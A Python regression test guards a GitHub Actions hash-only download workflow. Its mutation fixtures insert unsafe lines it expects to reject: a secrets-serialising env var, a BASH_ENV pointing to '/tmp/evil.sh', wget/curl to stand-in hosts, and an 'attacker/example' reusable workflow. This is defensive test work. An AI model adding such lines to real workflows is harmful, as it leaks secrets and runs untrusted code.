#!/usr/bin/env python3
"""Structural regression guard for the manual Oracle hash-only workflow.

Checks a fixed known workflow shape and representative unsafe mutations. This is
not a general YAML security proof or sandbox; it never dispatches the job,
fetches the archive, or accesses original game assets.
"""

from pathlib import Path
import re
import sys

WORKFLOW_DIR = Path(__file__).resolve().parents[2] / ".github" / "workflows"
WORKFLOW = WORKFLOW_DIR / "official-artifact-hash-bootstrap.yml"
CALLER_WORKFLOW = WORKFLOW_DIR / "asset-free-runtime.yml"


class GuardError(Exception):
    pass


def fail(message: str) -> None:
    raise GuardError(message)


def require(pattern: str, text: str, description: str, flags: int = 0) -> re.Match[str]:
    match = re.search(pattern, text, flags)
    if match is None:
        fail(f"required workflow structure missing: {description}")
    return match


def extract_script(source: str) -> str:
    lines = source.splitlines()
    markers = [index for index, line in enumerate(lines) if line == "        run: |"]
    if len(markers) != 1:
        fail("expected exactly one literal shell run block")
    result: list[str] = []
    end_index = len(lines)
    for index, line in enumerate(lines[markers[0] + 1 :], markers[0] + 1):
        if not line.strip():
            result.append("")
        elif line.startswith("          "):
            result.append(line[10:])
        else:
            end_index = index
            break
    if any(line.strip() for line in lines[end_index:]):
        fail("unexpected YAML content follows the sole shell run block")
    return "\n".join(result).rstrip("\n")


def check_source(source: str) -> None:
    # Require exact manual and reusable input schemas and defaults.
    event_start = source.find("\non:\n")
    permissions_start = source.find("\npermissions:", event_start + 1)
    if event_start < 0 or permissions_start < 0:
        fail("could not locate the top-level event block")
    event_block = source[event_start + 1 : permissions_start].rstrip("\n")
    require(
        r'\Aon:\n  workflow_dispatch:\n    inputs:\n      confirm_download:\n'
        r'        description: "[^"\n]+"\n        type: boolean\n'
        r"        required: true\n        default: false\n  workflow_call:\n    inputs:\n"
        r"      confirm_download:\n        description: \"[^\"]+\"\n"
        r"        type: boolean\n        required: true\Z",
        event_block,
        "manual and reusable confirmation inputs with false manual default",
    )

    if source.count("permissions: {}") != 2:
        fail("expected empty top-level and job token permissions only")
    require(r"(?m)^permissions: \{\}$", source, "empty top-level permissions")
    require(
        r"(?ms)^    if: >-\n"
        r"      inputs\.confirm_download == true &&\n"
        r"      \(\n"
        r"        \(\n"
        r"          github\.ref == 'refs/heads/main' &&\n"
        r"          github\.workflow_ref == 'SMlc666/entis-gls-godot/\.github/workflows/official-artifact-hash-bootstrap\.yml@refs/heads/main'\n"
        r"        \) \|\|\n"
        r"        \(\n"
        r"          github\.ref == 'refs/heads/compat/native-runtime-audit' &&\n"
        r"          github\.workflow_ref == 'SMlc666/entis-gls-godot/\.github/workflows/asset-free-runtime\.yml@refs/heads/compat/native-runtime-audit'\n"
        r"        \)\n"
        r"      \)$",
        source,
        "confirmed direct dispatch from main or exact reusable caller identity on the PR branch",
    )
    require(r"(?m)^    permissions: \{\}$", source, "empty job permissions")
    require(r"(?m)^    timeout-minutes: 70$", source, "bounded job timeout")
    require(r"(?m)^    runs-on: ubuntu-24\.04$", source, "GitHub-hosted runner selection")

    jobs_start = source.find("\njobs:\n")
    if jobs_start < 0:
        fail("jobs block missing")
    jobs_block = source[jobs_start + len("\njobs:\n") :]
    if re.findall(r"(?m)^  ([A-Za-z0-9_-]+):$", jobs_block) != ["hash-only"]:
        fail("expected exactly one hash-only job")
    if sum(line.startswith("      - ") for line in jobs_block.splitlines()) != 1:
        fail("expected exactly one step item, including anonymous run entries")
    if len(re.findall(r"(?m)^      - name:", jobs_block)) != 1:
        fail("expected exactly one named hash-only step")
    if re.search(r"(?m)^\s*uses:", source):
        fail("unexpected external Action dependency")
    for marker in (
        "secrets.",
        "github.token",
        "GITHUB_TOKEN",
        "vars.",
        "GITHUB_OUTPUT",
        "upload-artifact",
        "actions/cache",
        "YOSUGA_GAME_DIR",
    ):
        if marker in source:
            fail(f"unexpected workflow capability marker {marker!r}")

    script = extract_script(source)
    lines = source.splitlines()
    run_index = lines.index("        run: |")
    expected_header = [
        "name: Official artifact hash bootstrap (CI only)",
        "",
        "on:",
        "  workflow_dispatch:",
        "    inputs:",
        "      confirm_download:",
        '        description: "Confirm one-time download of the public EntisGLS 4.07.03 ZIP for hashing only"',
        "        type: boolean",
        "        required: true",
        "        default: false",
        "  workflow_call:",
        "    inputs:",
        "      confirm_download:",
        '        description: "Explicit caller confirmation for the hash-only download"',
        "        type: boolean",
        "        required: true",
        "",
        "permissions: {}",
        "",
        "jobs:",
        "  hash-only:",
        "    if: >-",
        "      inputs.confirm_download == true &&",
        "      (",
        "        (",
        "          github.ref == 'refs/heads/main' &&",
        "          github.workflow_ref == 'SMlc666/entis-gls-godot/.github/workflows/official-artifact-hash-bootstrap.yml@refs/heads/main'",
        "        ) ||",
        "        (",
        "          github.ref == 'refs/heads/compat/native-runtime-audit' &&",
        "          github.workflow_ref == 'SMlc666/entis-gls-godot/.github/workflows/asset-free-runtime.yml@refs/heads/compat/native-runtime-audit'",
        "        )",
        "      )",
        "    runs-on: ubuntu-24.04",
        "    permissions: {}",
        "    timeout-minutes: 70",
        "    steps:",
        "      - name: Download and hash package (no extraction or execution)",
        "        shell: bash",
        "        env:",
        "          RUNNER_TEMP: ${{ runner.temp }}",
        "          COMMIT_SHA: ${{ github.sha }}",
        "          RUN_ID: ${{ github.run_id }}",
        "          RUN_ATTEMPT: ${{ github.run_attempt }}",
        "          REF_NAME: ${{ github.ref }}",
        "        run: |",
    ]
    if lines[: run_index + 1] != expected_header:
        fail("workflow YAML header/step/env structure differs from the reviewed allowlist")
    require(
        r"(?m)^readonly source_url='https://www\.entis\.jp/gls/bin/EntisGLS4\.07\.03\.zip'$",
        script,
        "fixed official HTTPS source URL",
    )
    require(r"(?m)^readonly max_bytes=4000000000$", script, "fixed accepted byte limit")
    require(r"(?m)^readonly total_timeout_seconds=3600$", script, "fixed overall transfer deadline")
    require(r"(?m)^readonly attempt_timeout_seconds=1200$", script, "fixed per-attempt timeout")
    require(r"(?m)^readonly max_attempts=4$", script, "fixed bounded retry count")
    require(r"(?m)^readonly retry_delay_seconds=10$", script, "fixed retry delay")
    require(
        r'(?m)^if ! download_dir="\$\(mktemp -d -- "\$\{RUNNER_TEMP%/\}/entis-gls-hash\.XXXXXX"\)"; then$',
        script,
        "unique download directory under runner temporary storage",
    )
    require(
        r'(?m)^readonly archive="\$download_dir/EntisGLS4\.07\.03\.zip\.part"$',
        script,
        "partial archive confined to the unique temporary directory",
    )
    require(
        r'(?m)^readonly response_headers="\$download_dir/response\.headers"$',
        script,
        "response headers confined to the unique temporary directory",
    )
    require(r"(?m)^trap 'rm -rf -- \"\$download_dir\"' EXIT$", script, "temporary directory cleanup trap")
    require(r'(?m)^ulimit -S -f "\$\(\(max_bytes / 1024\)\)"$', script, "soft per-file size limit")
    require(r'(?m)^ulimit -H -f "\$\(\(max_bytes / 1024\)\)"$', script, "hard per-file size limit")
    require(
        r"(?ms)^\s*curl_args=\(curl --fail --silent --show-error --location\n"
        r"\s+--proto '=https' --proto-redir '=https' --max-redirs 0\n"
        r'\s+--connect-timeout 20 --max-time "\$request_timeout"\n'
        r'\s+--max-filesize "\$max_bytes" --header \'Accept-Encoding: identity\'\n'
        r'\s+--dump-header "\$response_headers" --output "\$archive"\n'
        r"\s+--write-out '%\{http_code\}'\)$",
        script,
        "fixed HTTPS transfer command with redirects denied and file output",
    )
    require(
        r'(?m)^\s*curl_args\+=\(--continue-at - --header "If-Range: \$resume_etag"\)$',
        script,
        "resumption only with a saved If-Range validator",
    )
    require(r"(?m)^\s*while \(\( attempt < max_attempts \)\); do$", script, "bounded manual retry loop")
    validation_init_index = script.find("response_validation_error=0")
    retry_loop_index = script.find("while (( attempt < max_attempts )); do")
    if validation_init_index < 0 or retry_loop_index < 0 or validation_init_index > retry_loop_index:
        fail("response validation status must be initialized before retry control flow")
    require(r"(?m)^\s*if \(\( remaining_seconds <= 0 \)\); then$", script, "overall transfer deadline enforcement")
    if '[[ "$1" =~ ^\\"[!#-~]*\\"$ ]]' not in script:
        fail("strong ETag validation missing")
    for marker, description in (
        ("--continue-at -", "range resumption"),
        ('"$http_status" != 206', "206 response requirement for resumed bytes"),
        ("^bytes[[:space:]]([0-9]+)-([0-9]+)/([0-9]+)$", "full Content-Range syntax validation"),
        ('"$response_etag" != "$resume_etag"', "strong ETag consistency check"),
        ('"$range_start" != "$bytes_before"', "exact Content-Range start validation"),
        ('elif [[ "$http_status" == 200 ]]', "only HTTP 200 may supply fresh archive bytes/validators"),
        ('elif (( curl_status == 22 )) && is_retryable_failure "$curl_status" "$http_status"', "only known transient HTTP errors may retry fresh attempts"),
        ('&& (( bytes_after == 0 )); then', "fresh HTTP errors may retry only without body bytes"),
        ("range_end_value + 1 != range_total_value", "complete Content-Range end validation"),
        ("bytes_after != range_total_value", "final archive size matches the advertised total"),
        ("bytes_after != bytes_before", "retryable HTTP error cannot append bytes to a partial archive"),
        ("is_retryable_failure", "retryable transport/status allowlist"),
        ("response_validation_error=1", "fail-closed response-validation handling"),
    ):
        if marker not in script:
            fail(f"required transfer safety condition missing: {description}")
    if "head -c" in script or "PIPESTATUS" in script or "| curl" in script:
        fail("obsolete/unbounded stream-pipeline download path remains")
    if 'http_status="$("${curl_args[@]}" 2>/dev/null)"' not in script:
        fail("raw curl diagnostics must remain suppressed")
    if script.count("curl_args=(curl") != 1 or re.search(r"(?m)^\s*curl(?:\s|$)", script):
        fail("expected exactly one guarded curl argument array and no direct curl invocation")
    for forbidden in ("wget ", "godot ", "wine ", "powershell", "yosuga.csx", ".noa", ".mei", ".eri", ".mio"):
        if forbidden in script:
            fail(f"forbidden external/runtime/game-resource surface in hash-only script: {forbidden}")
    normalized = script.replace("\\\n", " ")

    summary_match = require(
        r'(?ms)^\{\n(?P<body>.*?)^\} >> "\$GITHUB_STEP_SUMMARY"$',
        normalized,
        "single summary-only metadata output block",
    )
    summary_lines = [line.strip() for line in summary_match.group("body").splitlines() if line.strip()]
    expected_summary_lines = [
        r"printf '%s\n' '## Official artifact hash bootstrap — hash only'",
        r"printf '%s\n\n' '> **Provisional TOFU:** the first-run digest is not publisher-authenticated and is not verified against an independent trusted checksum/signature.'",
        r"printf -- '- Source URL/version: `%s` (EntisGLS 4.07.03)\n' \"$source_url\"",
        r"printf -- '- Effective URL: `%s`\n' \"$effective_url\"",
        r"printf -- '- SHA-256: `%s`\n' \"$digest\"",
        r"printf -- '- Size: `%s` bytes\n' \"$bytes\"",
        r"printf -- '- Attempts: `%s`\n' \"$attempt\"",
        r"printf -- '- HTTP status: `%s`\n' \"$http_status\"",
        r"printf -- '- Transfer duration: `%s` seconds\n' \"$elapsed_seconds\"",
        r"printf -- '- Timestamp (UTC): `%s`\n' \"$timestamp\"",
        r"printf -- '- Commit: `%s`\n' \"$COMMIT_SHA\"",
        r"printf -- '- Run: `%s` (attempt `%s`, ref `%s`)\n' \"$RUN_ID\" \"$RUN_ATTEMPT\" \"$REF_NAME\"",
        r"printf '\n%s\n' 'The archive was only downloaded to runner temporary storage and hashed; it was not extracted, inspected, installed, built, launched, or executed. It is deleted on exit. This is not Oracle readiness or compatibility evidence.'"
    ]
    expected_summary_lines = [line.replace(r'\"', '"') for line in expected_summary_lines]
    if summary_lines != expected_summary_lines:
        fail("summary block differs from the reviewed metadata-only output allowlist")

    if normalized.count('} >> "$GITHUB_STEP_SUMMARY"') != 1:
        fail("expected one summary-only metadata output block")
    if re.search(r"(?m)^\s*curl(?:\s|$)", script):
        fail("unexpected direct curl command outside the reviewed argument array")
    failure_index = script.find("if (( curl_status != 0 || response_validation_error != 0 )); then")
    size_check_index = script.find("if (( bytes <= 0 || bytes > max_bytes )); then")
    digest_index = script.find('digest="$(sha256sum -- "$archive"')
    if min(failure_index, size_check_index, digest_index) < 0 or not (
        failure_index < size_check_index < digest_index
    ):
        fail("hashing must occur only after successful transfer and final size validation")
    if "GITHUB_STEP_SUMMARY" not in script[digest_index:]:
        fail("hash summary must only follow successful transfer validation")


def check_caller_source(source: str) -> None:
    require(
        r"(?ms)^  workflow_dispatch:\n    inputs:\n      hash_only_bootstrap:\n"
        r'        description: "[^"\n]+"\n        type: boolean\n'
        r"        required: true\n        default: false$",
        source,
        "caller hash-only input defaulting to false",
    )
    require(
        r"(?ms)^  official-artifact-hash-bootstrap:\n"
        r"    name: Official artifact hash-only bootstrap\n"
        r"    if: >-\n"
        r"      github\.event_name == 'workflow_dispatch' &&\n"
        r"      github\.ref == 'refs/heads/compat/native-runtime-audit' &&\n"
        r"      inputs\.hash_only_bootstrap == true &&\n"
        r"      github\.repository == 'SMlc666/entis-gls-godot'\n"
        r"    uses: .*\n"
        r"    with:\n      confirm_download: \$\{\{ inputs\.hash_only_bootstrap \}\}\n"
        r"    permissions: \{\}$",
        source,
        "same-repository local reusable call with event/ref/input/repository gates and no permissions",
    )
    if "uses: ./.github/workflows/official-artifact-hash-bootstrap.yml" not in source:
        fail("reusable workflow must resolve locally from the caller commit")
    for job in ("synthetic-fixtures", "native-codec-fixtures"):
        match = require(
            rf"(?ms)^  {job}:\n.*?^    if: >-\n(?P<condition>.*?)(?=^    runs-on:)",
            source,
            f"{job} conditional exclusion",
        )
        condition = match.group("condition")
        if "inputs.hash_only_bootstrap != true" not in condition:
            fail(f"{job} does not skip true hash-only dispatches")
    require(
        r"(?ms)^  oracle-metadata-preflight:\n.*?^    if: >-\n"
        r"      github\.event_name == 'pull_request' &&\n"
        r"      github\.event\.action == 'labeled' &&\n"
        r"      github\.event\.label\.name == 'oracle-preflight'",
        source,
        "metadata preflight remains label-only",
    )


def expect_rejected(label: str, source: str) -> None:
    try:
        check_source(source)
    except GuardError:
        return
    fail(f"guard accepted unsafe mutation: {label}")


def main() -> None:
    source = WORKFLOW.read_text(encoding="utf-8")
    try:
        check_source(source)
        caller_source = CALLER_WORKFLOW.read_text(encoding="utf-8")
        check_caller_source(caller_source)
        mutations = [
            ("follow redirects", source.replace("--max-redirs 0", "--max-redirs 3", 1)),
            (
                "add an anonymous second step",
                source.replace("    steps:" + chr(10), "    steps:" + chr(10) + "      - run: curl https://example.invalid/archive.zip" + chr(10), 1),
            ),
            (
                "add a shell startup variable",
                source.replace(
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10),
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10) + "          BASH_ENV: /tmp/evil.sh" + chr(10),
                    1,
                ),
            ),
            (
                "add a secret serialization env expression",
                source.replace(
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10),
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10) + "          LEAK: ${{ toJSON(secrets) }}" + chr(10),
                    1,
                ),
            ),
            (
                "remove byte-range resumption",
                source.replace(
                    'curl_args+=(--continue-at - --header "If-Range: $resume_etag")',
                    'curl_args+=(--header "If-Range: $resume_etag")',
                    1,
                ),
            ),
            (
                "remove strong ETag consistency validation",
                source.replace('|| "$response_etag" != "$resume_etag"', "|| true", 1),
            ),
            (
                "remove Content-Range offset validation",
                source.replace('[[ "$range_start" != "$bytes_before"', '[[ "$range_start" == "$bytes_before"', 1),
            ),
            (
                "accept unexpected initial HTTP success status",
                source.replace('elif [[ "$http_status" == 200 ]]', 'elif [[ "$http_status" != 200 ]]', 1),
            ),
            (
                "accept a truncated successful range response",
                source.replace("range_end_value + 1 != range_total_value", "range_end_value + 1 == range_total_value", 1),
            ),
            (
                "ignore the final archive size against Content-Range total",
                source.replace("bytes_after != range_total_value", "bytes_after == range_total_value", 1),
            ),
            (
                "remove total transfer deadline",
                source.replace("readonly total_timeout_seconds=3600", "readonly total_timeout_seconds=0", 1),
            ),
            (
                "remove per-attempt timeout",
                source.replace("readonly attempt_timeout_seconds=1200", "readonly attempt_timeout_seconds=0", 1),
            ),
            ("remove bounded retry count", source.replace("readonly max_attempts=4", "readonly max_attempts=0", 1)),
            (
                "leave response validation status uninitialized",
                source.replace("response_validation_error=0", "response_validation_error=missing", 1),
            ),
            (
                "retry a fresh HTTP error with body bytes",
                source.replace("&& (( bytes_after == 0 )); then", "&& (( bytes_after >= 0 )); then", 1),
            ),
            (
                "expose raw curl diagnostics",
                source.replace('http_status="$("${curl_args[@]}" 2>/dev/null)"', 'http_status="$("${curl_args[@]}" 2>&1)"', 1),
            ),
            (
                "disable the soft kernel file-size limit",
                source.replace('ulimit -S -f "$((max_bytes / 1024))"', "ulimit -S -f unlimited", 1),
            ),
            (
                "disable the hard kernel file-size limit",
                source.replace('ulimit -H -f "$((max_bytes / 1024))"', "ulimit -H -f unlimited", 1),
            ),
            ("select a self-hosted runner", source.replace("runs-on: ubuntu-24.04", "runs-on: self-hosted", 1)),
            (
                "remove curl's known-size early limit",
                source.replace('--max-filesize "$max_bytes"', "--max-filesize unlimited", 1),
            ),
            (
                "add another network command",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          wget https://example.invalid/payload\n", 1),
            ),
            (
                "expose a secret expression",
                source.replace("RUNNER_TEMP: ${{ runner.temp }}", "RUNNER_TEMP: ${{ secrets.EXAMPLE }}", 1),
            ),
            (
                "add an upload action",
                source.replace(
                    "        shell: bash\n",
                    "        uses: actions/upload-artifact@v4\n        shell: bash\n",
                    1,
                ),
            ),
            (
                "launch a runtime",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          godot --headless\n", 1),
            ),
            (
                "read a game asset",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          cat yosuga.csx\n", 1),
            ),
            ("add a push trigger", source.replace("  workflow_dispatch:\n", "  push:\n  workflow_dispatch:\n", 1)),
            (
                "broaden reusable callee ref",
                source.replace("refs/heads/compat/native-runtime-audit", "refs/heads/*", 1),
            ),
            (
                "remove callee confirmation gate",
                source.replace("      inputs.confirm_download == true", "      true", 1),
            ),
            (
                "allow direct standalone dispatch on PR ref",
                source.replace(
                    "github.workflow_ref == 'SMlc666/entis-gls-godot/.github/workflows/asset-free-runtime.yml@refs/heads/compat/native-runtime-audit'",
                    "github.workflow_ref == 'SMlc666/entis-gls-godot/.github/workflows/official-artifact-hash-bootstrap.yml@refs/heads/compat/native-runtime-audit'",
                    1,
                ),
            ),
            (
                "drop reusable caller workflow identity gate",
                source.replace(
                    "github.workflow_ref == 'SMlc666/entis-gls-godot/.github/workflows/asset-free-runtime.yml@refs/heads/compat/native-runtime-audit'",
                    "true",
                    1,
                ),
            ),
            (
                "make manual confirmation default true",
                source.replace("        default: false", "        default: true", 1),
            ),
        ]
        for label, mutant in mutations:
            if mutant == source:
                fail(f"mutation fixture did not apply: {label}")
            expect_rejected(label, mutant)

        caller_mutations = [
            (
                "remove caller branch gate",
                caller_source.replace("      github.ref == 'refs/heads/compat/native-runtime-audit' &&\n", "", 1),
            ),
            (
                "broaden caller confirmation gate",
                caller_source.replace("      inputs.hash_only_bootstrap == true &&\n", "      true &&\n", 1),
            ),
            (
                "use external reusable workflow",
                caller_source.replace(
                    "uses: ./.github/workflows/official-artifact-hash-bootstrap.yml",
                    "uses: attacker/example/.github/workflows/hash.yml@main",
                    1,
                ),
            ),
            (
                "escalate reusable job permissions",
                caller_source.replace("    permissions: {}", "    permissions:\n      contents: write", 1),
            ),
            (
                "run fixtures with hash-only dispatch",
                caller_source.replace("inputs.hash_only_bootstrap != true", "inputs.hash_only_bootstrap == false", 1),
            ),
        ]
        for label, mutant in caller_mutations:
            if mutant == caller_source:
                fail(f"mutation fixture did not apply: {label}")
            try:
                check_caller_source(mutant)
            except GuardError:
                continue
            fail(f"guard accepted unsafe caller mutation: {label}")
    except GuardError as error:
        print(f"FAIL Oracle hash-bootstrap guard: {error}", file=sys.stderr)
        raise SystemExit(1) from error
    print(
        f"PASS Oracle hash-bootstrap structure and "
        f"{len(mutations) + len(caller_mutations)} mutation guards"
    )


if __name__ == "__main__":
    main()
